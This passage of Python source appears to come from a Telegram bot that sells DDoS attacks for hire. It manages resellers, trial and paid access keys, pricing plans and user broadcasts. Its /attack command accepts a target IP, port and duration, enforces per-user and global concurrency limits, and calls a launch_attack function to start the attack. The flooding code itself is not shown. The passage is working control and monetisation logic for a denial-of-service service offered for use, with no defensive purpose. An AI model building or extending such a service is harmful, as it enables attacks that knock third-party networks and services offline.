            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
            f"👥 Total Users: {total_users}\n"
            f"✅ Sent: 0\n"
            f"❌ Failed: 0\n\n"
            f"⏳ Sending..."
        )
        
        for idx, user in enumerate(all_users, 1):
            user_id = user.get('user_id')
            if user_id:
                try:
                    await context.bot.send_message(chat_id=user_id, text=broadcast_text)
                    success_count += 1
                except Exception as e:
                    fail_count += 1
                    logger.error(f"Failed to send broadcast to {user_id}: {e}")
                
                if idx % 10 == 0:
                    try:
                        await processing_msg.edit_text(
                            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
                            f"     BROADCAST IN PROGRESS\n"
                            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
                            f"👥 Total Users: {total_users}\n"
                            f"✅ Sent: {success_count}\n"
                            f"❌ Failed: {fail_count}\n\n"
                            f"📊 Progress: {idx}/{total_users}\n"
                            f"⏳ Sending..."
                        )
                    except:
                        pass
                
                await asyncio.sleep(0.1)
        
        db.save_broadcast(message, update.effective_user.id, admin_name, success_count, fail_count)
        
        report = (
            f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
            f"     BROADCAST COMPLETED\n"
            f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
            f"┌─────────────────────────┐\n"
            f"│ 📝 MESSAGE: {message[:50]}{'...' if len(message) > 50 else ''}\n"
            f"│ 👥 TOTAL USERS: {total_users}\n"
            f"│ ✅ SUCCESSFUL: {success_count}\n"
            f"│ ❌ FAILED: {fail_count}\n"
            f"│ 📊 SUCCESS RATE: {(success_count/total_users*100):.1f}%\n"
            f"└─────────────────────────┘\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        
        await processing_msg.edit_text(report)
        del context.user_data['broadcast_message']
        
    except Exception as e:
        logger.error(f"Confirm broadcast error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def cancel_broadcast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if 'broadcast_message' in context.user_data:
            del context.user_data['broadcast_message']
            await update.message.reply_text("❌ Broadcast cancelled.")
        else:
            await update.message.reply_text("❌ No pending broadcast to cancel.")
    except Exception as e:
        logger.error(f"Cancel broadcast error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def broadcast_test_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if not context.args:
            await update.message.reply_text("❌ Usage: /broadcast_test <message>")
            return
        
        message = ' '.join(context.args)
        
        test_message = (
            f"🧪━━━━━━━━━━━━━━━━━━━━━━━🧪\n"
            f"     TEST BROADCAST\n"
            f"🧪━━━━━━━━━━━━━━━━━━━━━━━🧪\n\n"
            f"{message}\n\n"
            f"┌─────────────────────────┐\n"
            f"│ ✅ This is a TEST message\n"
            f"│ 📅 {get_current_time().strftime('%Y-%m-%d %H:%M:%S UTC')}\n"
            f"└─────────────────────────┘\n\n"
            f"💡 To send to all users, use:\n"
            f"├─ /broadcast {message}\n"
            f"└─ Then /confirm_broadcast\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        
        await update.message.reply_text(test_message)
        
    except Exception as e:
        logger.error(f"Broadcast test error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def broadcast_status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        db = context.bot_data.get('db')
        broadcasts = db.get_broadcast_history(limit=10)
        
        if not broadcasts:
            await update.message.reply_text(
                "📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
                "     BROADCAST HISTORY\n"
                "📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
                "❌ No broadcast history found.\n\n"
                "💡 Use /broadcast to send your first broadcast!\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
            return
        
        message = (
            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n"
            f"     BROADCAST HISTORY\n"
            f"📢━━━━━━━━━━━━━━━━━━━━━━━📢\n\n"
            f"📊 Last {len(broadcasts)} broadcasts:\n\n"
        )
        
        for idx, broadcast in enumerate(broadcasts, 1):
            timestamp = broadcast.get('timestamp')
            time_str = timestamp[:16] if timestamp else 'Unknown'
            success = broadcast.get('success_count', 0)
            fail = broadcast.get('fail_count', 0)
            total = broadcast.get('total_recipients', 0)
            sent_by = broadcast.get('sent_by_name', broadcast.get('sent_by', 'Unknown'))
            msg_preview = broadcast.get('message', '')[:50]
            
            message += (
                f"{idx}. 📅 {time_str}\n"
                f"   👤 By: {sent_by}\n"
                f"   ✅ Success: {success} | ❌ Failed: {fail} | 👥 Total: {total}\n"
                f"   📝 \"{msg_preview}{'...' if len(broadcast.get('message', '')) > 50 else ''}\"\n\n"
            )
        
        message += (
            f"━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 Use /broadcast to send new message!"
        )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Broadcast status error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ============= Trial Key Commands =============
@reseller_or_owner_required
async def trial_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Generate trial keys for users"""
    try:
        user_id = update.effective_user.id
        username = update.effective_user.username
        db = context.bot_data.get('db')
        
        if len(context.args) < 1:
            await update.message.reply_text(
                "🎟️━━━━━━━━━━━━━━━━━━━━━━━🎟️\n"
                "     TRIAL KEY GENERATOR\n"
                "🎟️━━━━━━━━━━━━━━━━━━━━━━━🎟️\n\n"
                "❌ Usage: /trial <number_of_keys>\n\n"
                "Example: /trial 5\n\n"
                "📝 Details:\n"
                f"├─• Each key valid for {TRIAL_DURATION_HOURS} hours\n"
                "├─• Each key gives trial access\n"
                f"├─• Max {MAX_TRIAL_KEYS_PER_COMMAND} keys per command\n"
                "└─• Trial users get full access temporarily\n\n"
                "⚠️ Only resellers and owner can use this!"
            )
            return
        
        count = int(context.args[0])
        
        if count < 1:
            await update.message.reply_text("❌ Number of keys must be at least 1.")
            return
        
        if count > MAX_TRIAL_KEYS_PER_COMMAND:
            await update.message.reply_text(f"❌ Maximum {MAX_TRIAL_KEYS_PER_COMMAND} keys per command.")
            return
        
        processing_msg = await update.message.reply_text(
            f"🔄 Generating {count} trial key(s)...\n"
            f"⏳ Please wait..."
        )
        
        keys = db.create_multiple_trial_keys(count, TRIAL_DURATION_HOURS, user_id, username)
        
        if keys:
            current_time = get_current_time()
            expires_at = current_time + timedelta(hours=TRIAL_DURATION_HOURS)
            
            message = (
                f"🎟️━━━━━━━━━━━━━━━━━━━━━━━🎟️\n"
                f"     ✅ TRIAL KEYS GENERATED ✅\n"
                f"🎟️━━━━━━━━━━━━━━━━━━━━━━━🎟️\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 📊 TOTAL: {len(keys)}\n"
                f"│ ⏰ VALIDITY: {TRIAL_DURATION_HOURS} HOURS\n"
                f"│ 📅 EXPIRES: {expires_at.strftime('%Y-%m-%d %H:%M:%S UTC')}\n"
                f"│ 👤 GENERATED BY: {'Owner' if user_id == OWNER_ID else f'@{username or user_id}'}\n"
                f"└─────────────────────────┘\n\n"
                f"🔑 TRIAL KEYS:\n"
            )
            
            for idx, key in enumerate(keys, 1):
                message += f"{idx}. `{key}`\n"
            
            message += (
                f"\n💡 Users can redeem using: `/redeem <key>`\n"
                f"⚠️ Trial keys expire in {TRIAL_DURATION_HOURS} hours!\n\n"
                f"📝 NOTE:\n"
                f"├─• Each key works for ONE user\n"
                f"├─• Trial users get {MAX_CONCURRENT_ATTACKS_PER_USER} concurrent attacks\n"
                f"└─• Upgrade to paid key for longer access\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
            
            await processing_msg.edit_text(message)
        else:
            await processing_msg.edit_text("❌ Failed to generate trial keys. Please try again.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid number. Please enter a valid number.")
    except Exception as e:
        logger.error(f"Trial command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@reseller_or_owner_required
async def trialstats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """View trial key statistics"""
    try:
        user_id = update.effective_user.id
        db = context.bot_data.get('db')
        
        if user_id == OWNER_ID:
            trial_keys = db.get_keys(include_trial=True)
            trial_keys = [k for k in trial_keys if k.get('is_trial')]
        else:
            trial_keys = db.get_keys(created_by=user_id, include_trial=True)
            trial_keys = [k for k in trial_keys if k.get('is_trial')]
        
        total = len(trial_keys)
        redeemed = sum(1 for k in trial_keys if k.get('is_redeemed', 0))
        unused = sum(1 for k in trial_keys if not k.get('is_redeemed', 0))
        
        message = (
            f"🎟️━━━━━━━━━━━━━━━━━━━━━━━🎟️\n"
            f"     TRIAL KEY STATISTICS\n"
            f"🎟️━━━━━━━━━━━━━━━━━━━━━━━🎟️\n\n"
            f"┌─────────────────────────┐\n"
            f"│ 📝 TOTAL KEYS: {total}\n"
            f"│ ✅ REDEEMED: {redeemed}\n"
            f"│ ⏳ UNUSED: {unused}\n"
            f"│ ⏰ VALIDITY: {TRIAL_DURATION_HOURS} HOURS\n"
            f"└─────────────────────────┘\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 Use /trial <count> to generate trial keys!"
        )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Trialstats command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ============= Key Management Commands =============
@reseller_or_owner_required
async def genkey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text(
                "❌ Usage: /genkey <days>\n\n"
                "Example: /genkey 30\n"
                "Example: /genkey 7\n"
                "Example: /genkey 365\n\n"
                "📅 Days: 1 to 365 days\n\n"
                "💡 For trial keys, use /trial command"
            )
            return
        
        days = int(context.args[0])
        
        if days < 1:
            await update.message.reply_text("❌ Days must be at least 1 day.")
            return
        
        if days > 365:
            await update.message.reply_text("❌ Maximum days is 365.")
            return
        
        user_id = update.effective_user.id
        username = update.effective_user.username
        db = context.bot_data.get('db')
        
        key = db.create_key(days, user_id, username)
        
        if key:
            if db.is_reseller(user_id):
                db.increment_reseller_keys(user_id)
            
            current_time = get_current_time()
            expires_at = current_time + timedelta(days=days)
            
            message = (
                f"🔑━━━━━━━━━━━━━━━━━━━━━━━🔑\n"
                f"     ✅ KEY GENERATED ✅\n"
                f"🔑━━━━━━━━━━━━━━━━━━━━━━━🔑\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 📋 KEY: `{key}`\n"
                f"│ 📅 DAYS: `{days}`\n"
                f"│ ⏰ EXPIRES: `{expires_at.strftime('%Y-%m-%d %H:%M:%S UTC')}`\n"
                f"│ 👤 GENERATED BY: {'Owner' if user_id == OWNER_ID else f'@{username or user_id}'}\n"
                f"│ 🕐 GENERATED AT: `{current_time.strftime('%Y-%m-%d %H:%M:%S UTC')}`\n"
                f"└─────────────────────────┘\n\n"
                f"💡 User can redeem using: `/redeem {key}`\n"
                f"⚠️ Key will expire in {days} days if not used!\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
        else:
            message = "❌ Failed to generate key. Please try again."
        
        await update.message.reply_text(message)
        
    except ValueError:
        await update.message.reply_text("❌ Invalid days. Please use a number (1-365).")
    except Exception as e:
        logger.error(f"Genkey error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def delkey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text(
                "❌ Usage: /delkey <key>\n\n"
                "Example: /delkey ABC123XYZ\n\n"
                "⚠️ Note: This will also revoke access for any user who used this key!"
            )
            return
        
        key = context.args[0].upper()
        db = context.bot_data.get('db')
        
        if db.delete_key(key):
            message = (
                f"🗑️━━━━━━━━━━━━━━━━━━━━━━━🗑️\n"
                f"     ✅ KEY DELETED ✅\n"
                f"🗑️━━━━━━━━━━━━━━━━━━━━━━━🗑️\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 🔑 KEY: `{key}`\n"
                f"└─────────────────────────┘\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
        else:
            message = "❌ Failed to delete key."
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Delkey error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@reseller_or_owner_required
async def keys_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        db = context.bot_data.get('db')
        show_all = False
        
        if len(context.args) > 0 and context.args[0].lower() == "all":
            if user_id == OWNER_ID:
                show_all = True
            else:
                await update.message.reply_text("❌ Only owner can view all keys.")
                return
        
        if show_all:
            keys = db.get_keys(show_all=True)
            title = "ALL KEYS (Owner View)"
        else:
            keys = db.get_keys(created_by=user_id)
            title = "YOUR GENERATED KEYS"
        
        if not keys:
            await update.message.reply_text(
                f"📭 No keys found.\n\n"
                f"Use /genkey <days> to generate a paid key.\n"
                f"Use /trial <count> to generate trial keys."
            )
            return
        
        stats = db.get_key_stats()
        current_time = get_current_time()
        
        message = (
            f"🔑━━━━━━━━━━━━━━━━━━━━━━━🔑\n"
            f"     {title}\n"
            f"🔑━━━━━━━━━━━━━━━━━━━━━━━🔑\n\n"
            f"📊 KEY STATISTICS:\n"
            f"┌─────────────────────────┐\n"
            f"│ 📝 TOTAL: {stats['total']}\n"
            f"│ ✅ REDEEMED: {stats['redeemed']}\n"
            f"│ ⏳ UNUSED: {stats['unused']}\n"
            f"│ ⏰ EXPIRED: {stats['expired']}\n"
            f"│ 🎟️ TRIAL KEYS: {stats['trial']}\n"
            f"└─────────────────────────┘\n\n"
            f"📋 KEY LIST:\n"
        )
        
        for idx, key_data in enumerate(keys[:20], 1):
            if key_data.get('is_redeemed', 0):
                status = "✅ REDEEMED"
                redeemed_info = f"\n   └─👤 REDEEMED BY: {key_data.get('redeemed_by_name', key_data.get('redeemed_by'))}"
            else:
                status = "⏳ UNUSED"
                redeemed_info = ""
            
            key_type = "🎟️ TRIAL" if key_data.get('is_trial') else "🔑 PAID"
            expires_str = key_data.get('expires_at', 'N/A')[:10] if key_data.get('expires_at') else 'N/A'
            
            message += (
                f"\n{idx}. {key_type} `{key_data['key']}`\n"
                f"   ├─📊 STATUS: {status}\n"
                f"   ├─⏰ EXPIRES: {expires_str}\n"
                f"   └─🕐 CREATED: {key_data.get('created_at', 'N/A')[:16] if key_data.get('created_at') else 'N/A'}{redeemed_info}\n"
            )
        
        if len(keys) > 20:
            message += f"\n*And {len(keys) - 20} more keys...*"
        
        message += f"\n━━━━━━━━━━━━━━━━━━━━━━━"
        
        if len(message) > 4000:
            message = message[:4000] + "\n\n... (truncated)"
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Keys command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ============= Redeem Command =============
async def redeem_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text(
                "❌ Usage: /redeem <key>\n\n"
                "Example: /redeem ABC123XYZ\n"
                "Example: /redeem TRIAL_ABC12345\n\n"
                "This will activate your account with the specified key."
            )
            return
        
        key = context.args[0].upper()
        user_id = update.effective_user.id
        username = update.effective_user.username
        db = context.bot_data.get('db')
        
        processing_msg = await update.message.reply_text(
            "🔄━━━━━━━━━━━━━━━━━━━━━━━🔄\n"
            "     PROCESSING KEY...\n"
            "🔄━━━━━━━━━━━━━━━━━━━━━━━🔄\n\n"
            f"🔑 Key: `{key}`\n"
            f"👤 User: @{username or user_id}\n\n"
            f"⏳ Please wait..."
        )
        
        if await is_user_approved(user_id, db):
            user_data = db.get_user(user_id)
            expires_at = user_data.get("expires_at")
            if expires_at:
                expires_at = make_aware(expires_at)
                days_left = (expires_at - get_current_time()).days
                await processing_msg.edit_text(
                    f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n"
                    f"     ACCOUNT ALREADY ACTIVE\n"
                    f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n\n"
                    f"📅 Expires in: {days_left} days\n"
                    f"You don't need to redeem a key."
                )
                return
        
        result = db.redeem_key(key, user_id, username)
        
        if result.get("success"):
            days = result.get("days")
            created_by = result.get("created_by")
            is_trial = result.get("is_trial", False)
            hours = result.get("hours")
            
            user = db.get_user(user_id)
            expires_at = user.get("expires_at")
            expires_str = expires_at[:19] if expires_at else 'N/A'
            
            if is_trial:
                message = (
                    f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
                    f"     🎉 TRIAL KEY REDEEMED SUCCESSFULLY 🎉\n"
                    f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
                    f"┌─────────────────────────┐\n"
                    f"│ 🔑 KEY: `{key}`\n"
                    f"│ ⏰ VALIDITY: {TRIAL_DURATION_HOURS} HOURS\n"
                    f"│ 📅 EXPIRES ON: `{expires_str}`\n"
                    f"│ 👤 APPROVED BY: `{created_by}`\n"
                    f"│ 🎟️ TYPE: TRIAL ACCESS\n"
                    f"└─────────────────────────┘\n\n"
                    f"🎉 CONGRATULATIONS! Your trial account is now active.\n\n"
                    f"📱 AVAILABLE COMMANDS:\n"
                    f"├─🔹 /attack ip port duration - Launch attack\n"
                    f"├─🔹 /myinfo - View account info\n"
                    f"├─🔹 /myattacks - Check active attacks\n"
                    f"├─🔹 /price - View pricing plans\n"
                    f"└─🔹 /help - Show all commands\n\n"
                    f"⚠️ You can run up to {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!\n"
                    f"💡 Upgrade to paid key for longer access!\n\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━"
                )
            else:
                message = (
                    f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
                    f"     🎉 KEY REDEEMED SUCCESSFULLY 🎉\n"
                    f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
                    f"┌─────────────────────────┐\n"
                    f"│ 🔑 KEY: `{key}`\n"
                    f"│ 📅 DAYS: `{days}`\n"
                    f"│ 📅 EXPIRES ON: `{expires_str}`\n"
                    f"│ 👤 APPROVED BY: `{created_by}`\n"
                    f"└─────────────────────────┘\n\n"
                    f"🎉 CONGRATULATIONS! Your account is now active.\n\n"
                    f"📱 AVAILABLE COMMANDS:\n"
                    f"├─🔹 /attack ip port duration - Launch attack\n"
                    f"├─🔹 /myinfo - View account info\n"
                    f"├─🔹 /myattacks - Check active attacks\n"
                    f"├─🔹 /price - View pricing plans\n"
                    f"└─🔹 /help - Show all commands\n\n"
                    f"⚠️ You can run up to {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!\n\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━"
                )
        else:
            error = result.get("error", "Unknown error")
            message = (
                f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n"
                f"     ❌ KEY REDEMPTION FAILED ❌\n"
                f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 🔑 KEY: `{key}`\n"
                f"│ ⚠️ ERROR: `{error}`\n"
                f"└─────────────────────────┘\n\n"
                f"🔍 POSSIBLE REASONS:\n"
                f"├─• Invalid key\n"
                f"├─• Key already used\n"
                f"├─• Key has expired\n"
                f"└─• Your account is already active\n\n"
                f"💡 Contact the administrator for a new key.\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
        
        await processing_msg.edit_text(message)
        
    except Exception as e:
        logger.error(f"Redeem error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

# ============= Price Command =============
async def price_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show pricing plans for bot access"""
    try:
        user_id = update.effective_user.id
        db = context.bot_data.get('db')
        username = update.effective_user.username or str(user_id)
        
        is_approved = await is_user_approved(user_id, db)
        
        message = (
            f"💰━━━━━━━━━━━━━━━━━━━━━━━💰\n"
            f"     PRICING PLANS\n"
            f"💰━━━━━━━━━━━━━━━━━━━━━━━💰\n\n"
            f"┌─────────────────────────┐\n"
            f"│     BASIC PLAN          │\n"
            f"├─────────────────────────┤\n"
            f"│ 💵 PRICE: 499\n"
            f"│ 📅 DURATION: 7 DAYS\n"
            f"│ 🎯 ATTACKS: UNLIMITED\n"
            f"│ ⚡ MAX DURATION: {MAX_ATTACK_DURATION}s\n"
            f"│ 🔄 CONCURRENT: {MAX_CONCURRENT_ATTACKS_PER_USER}\n"
            f"└─────────────────────────┘\n\n"
            f"┌─────────────────────────┐\n"
            f"│     PRO PLAN            │\n"
            f"├─────────────────────────┤\n"
            f"│ 💵 PRICE: 1200\n"
            f"│ 📅 DURATION: 30 DAYS\n"
            f"│ 🎯 ATTACKS: UNLIMITED\n"
            f"│ ⚡ MAX DURATION: {MAX_ATTACK_DURATION}s\n"
            f"│ 🔄 CONCURRENT: {MAX_CONCURRENT_ATTACKS_PER_USER}\n"
            f"└─────────────────────────┘\n\n"
        )
        
        if is_approved:
            user_data = db.get_user(user_id)
            expires_at = user_data.get("expires_at")
            if expires_at:
                expires_at = make_aware(expires_at)
                days_left = (expires_at - get_current_time()).days
                if days_left < 0:
                    days_left = 0
                message += (
                    f"✅ YOUR STATUS: ACTIVE\n"
                    f"📅 Days Remaining: {days_left}\n\n"
                    f"💡 You can run {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!\n\n"
                    f"💡 To extend your access:\n"
                    f"├─• Contact: Owner\n"
                    f"└─• Use new key with /redeem\n\n"
                )
            else:
                message += (
                    f"✅ YOUR STATUS: ACTIVE\n\n"
                    f"💡 You can run {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!\n\n"
                    f"💡 To extend your access:\n"
                    f"├─• Contact: Owner\n"
                    f"└─• Use new key with /redeem\n\n"
                )
        else:
            message += (
                f"❌ YOUR STATUS: NOT APPROVED\n\n"
                f"💡 TO PURCHASE:\n"
                f"├─• Contact: Owner\n"
                f"└─• Get key after payment\n\n"
                f"🔄 HAVE A KEY?\n"
                f"└─ Use /redeem [your_key]\n\n"
                f"🎟️ WANT A TRIAL?\n"
                f"└─ Contact reseller for {TRIAL_DURATION_HOURS} hour trial key\n\n"
            )
        
        message += (
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Price command error: {e}")
        await update.message.reply_text("❌ Error loading pricing information. Please try again later.")

# ============= Attack Command =============
async def attack_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    db = context.bot_data.get('db')
    
    # Check if this is a private chat (personal use)
    is_private_chat = update.effective_chat.type == 'private'
    
    # Check if user is allowed for personal use
    can_use_personal = db.can_use_personal(user_id)
    
    # BLOCK PRIVATE CHAT USAGE UNLESS USER IS IN PERSONAL USE LIST
    if is_private_chat and not can_use_personal:
        await update.message.reply_text(
            f"🚫━━━━━━━━━━━━━━━━━━━━━━━🚫\n"
            f"     PERSONAL USE BLOCKED\n"
            f"🚫━━━━━━━━━━━━━━━━━━━━━━━🚫\n\n"
            f"┌─────────────────────────┐\n"
            f"│ ❌ Personal/Private use\n"
            f"│    of this bot is NOT\n"
            f"│    allowed!\n"
            f"└─────────────────────────┘\n\n"
            f"✅ ALLOWED USAGE:\n"
            f"├─• Use bot in authorized groups only\n"
            f"├─• Contact owner for group access\n"
            f"└─• Contact owner for personal permission\n\n"
            f"🆔 Your ID: {user_id}\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        return
    
    # Check if in group/supergroup
    if update.effective_chat.type in ['group', 'supergroup']:
        if not db.is_group_allowed(chat_id):
            await update.message.reply_text(
                f"❌ This group is NOT authorized to use the bot!\n\n"
                f"Please contact the administrator."
            )
            return
    
    # Check if user is approved
    if not await is_user_approved(user_id, db):
        await update.message.reply_text(
            f"❌ Access Denied!\n\n"
            f"Your account is not approved or has expired.\n"
            f"Use /redeem if you have a key or /price to purchase."
        )
        return
    
    # Check user's active attack count
    user_active_count = get_user_active_attack_count(user_id)
    
    # Check if user has reached their limit
    if user_active_count >= MAX_CONCURRENT_ATTACKS_PER_USER:
        slot_display = format_attack_slots(user_active_count, MAX_CONCURRENT_ATTACKS_PER_USER)
        await update.message.reply_text(
            f"⏳━━━━━━━━━━━━━━━━━━━━━━━⏳\n"
            f"     ATTACK LIMIT REACHED\n"
            f"⏳━━━━━━━━━━━━━━━━━━━━━━━⏳\n\n"
            f"┌─────────────────────────┐\n"
            f"│ ⚠️ You have reached your\n"
            f"│    concurrent attack limit!\n"
            f"│\n"
            f"│ 📊 YOUR ACTIVE: {user_active_count}/{MAX_CONCURRENT_ATTACKS_PER_USER}\n"
            f"└─────────────────────────┘\n\n"
            f"🎮 YOUR SLOTS:\n{slot_display}\n\n"
            f"💡 Please wait for some attacks\n"
            f"   to finish before starting new ones.\n\n"
            f"📊 Use /myattacks to check status\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        return
    
    # Check global attack limit
    total_active = get_total_active_attacks()
    if total_active >= MAX_TOTAL_CONCURRENT_ATTACKS:
        await update.message.reply_text(
            f"🌍━━━━━━━━━━━━━━━━━━━━━━━🌍\n"
            f"     SYSTEM AT CAPACITY\n"
            f"🌍━━━━━━━━━━━━━━━━━━━━━━━🌍\n\n"
            f"┌─────────────────────────┐\n"
            f"│ ⚠️ Server is at maximum\n"
            f"│    attack capacity!\n"
            f"│\n"
            f"│ 📊 TOTAL ACTIVE: {total_active}/{MAX_TOTAL_CONCURRENT_ATTACKS}\n"
            f"└─────────────────────────┘\n\n"
            f"💡 Please try again in a few moments.\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        return
    
    # Parse arguments
    if len(context.args) != 3:
        blocked_ports_str = get_blocked_ports_list()
        await update.message.reply_text(
            f"❌ Usage: /attack ip port duration\n\n"
            f"Example: /attack 192.168.1.1 80 60\n\n"
            f"Parameters:\n"
            f"• ip - Target IP address\n"
            f"• port - Port number (1-65535)\n"
            f"• duration - Seconds ({MIN_ATTACK_DURATION}-{MAX_ATTACK_DURATION})\n\n"
            f"📊 YOUR CAPACITY: {user_active_count}/{MAX_CONCURRENT_ATTACKS_PER_USER} active\n"
            f"🚫 Blocked Ports: {blocked_ports_str}"
        )
        return
    
    ip = context.args[0]
    port_str = context.args[1]
    duration_str = context.args[2]
    
    # Validate IP
    ip_pattern = re.compile(r'^(\d{1,3}\.){3}\d{1,3}$')
    if not ip_pattern.match(ip):
        await update.message.reply_text("❌ Invalid IP address format.")
        return
    
    # Validate port
    try:
        port = int(port_str)
        if port < MIN_PORT or port > MAX_PORT:
            await update.message.reply_text(f"❌ Invalid port. Must be between {MIN_PORT} and {MAX_PORT}.")
            return
        if is_port_blocked(port):
            blocked_ports_str = get_blocked_ports_list()
            await update.message.reply_text(
                f"❌ Port {port} is blocked!\n\n"
                f"🚫 Blocked ports: {blocked_ports_str}"
            )
            return
    except ValueError:
        await update.message.reply_text("❌ Invalid port.")
        return
    
    # Validate duration
    try:
        duration = int(duration_str)
        if duration < MIN_ATTACK_DURATION:
            await update.message.reply_text(f"❌ Invalid duration. Minimum is {MIN_ATTACK_DURATION} seconds.")
            return
        if duration > MAX_ATTACK_DURATION:
            original_duration = duration
            duration = MAX_ATTACK_DURATION
            await update.message.reply_text(f"⚠️ Duration {original_duration}s exceeds maximum limit of {MAX_ATTACK_DURATION}s! Auto-adjusted to {MAX_ATTACK_DURATION}s.")
    except ValueError:
        await update.message.reply_text("❌ Invalid duration.")
        return
    
    # Determine concurrent value based on user role
    concurrent = 1
    if user_id == OWNER_ID:
        concurrent = 3
    elif db.is_reseller(user_id):
        concurrent = 2
    
    # Launch attack
    status_msg = await update.message.reply_text(
        f"🎯━━━━━━━━━━━━━━━━━━━━━━━🎯\n"
        f"     🚀 LAUNCHING ATTACK 🚀\n"
        f"🎯━━━━━━━━━━━━━━━━━━━━━━━🎯\n\n"
        f"┌─────────────────────────┐\n"
        f"│ ⚡ TARGET: {ip}:{port}\n"
        f"│ ⏱️ DURATION: {duration}s\n"
        f"│ 🔄 CONCURRENT: {concurrent}\n"
        f"│ 📊 YOUR ACTIVE: {user_active_count + 1}/{MAX_CONCURRENT_ATTACKS_PER_USER}\n"
        f"│ 🌍 TOTAL ACTIVE: {total_active + 1}/{MAX_TOTAL_CONCURRENT_ATTACKS}\n"
        f"│ 🕐 STARTED: {get_current_time().strftime('%H:%M:%S UTC')}\n"
        f"└─────────────────────────┘\n\n"
        f"🔄 Attack in progress...\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━"
    )
    
    response = launch_attack(ip, port, duration, concurrent)
    
    if response.get("success"):
        attack_data = response.get("attack", {})
        attack_id = response.get("attack_id", str(uuid.uuid4()))
        ends_at = get_current_time() + timedelta(seconds=duration)
        
        # Log to database
        log_id = db.log_attack(user_id, ip, port, duration, "success", str(response))
        
        # Store in active attacks
        unique_attack_id = str(uuid.uuid4())
        active_attacks[unique_attack_id] = {
            'user_id': user_id,
            'chat_id': chat_id,
            'message_id': status_msg.message_id,
            'target': ip,
            'port': port,
            'duration': duration,
            'ends_at': ends_at,
            'attack_api_id': attack_id,
            'concurrent': concurrent
        }
        
        if user_id not in user_active_attacks:
            user_active_attacks[user_id] = set()
        user_active_attacks[user_id].add(unique_attack_id)
        
        new_user_active = get_user_active_attack_count(user_id)
        new_total_active = get_total_active_attacks()
        slot_display = format_attack_slots(new_user_active, MAX_CONCURRENT_ATTACKS_PER_USER)
        
        message = (
            f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
            f"     ✅ ATTACK LAUNCHED ✅\n"
            f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
            f"┌─────────────────────────┐\n"
            f"│ 🎯 TARGET: {ip}:{port}\n"
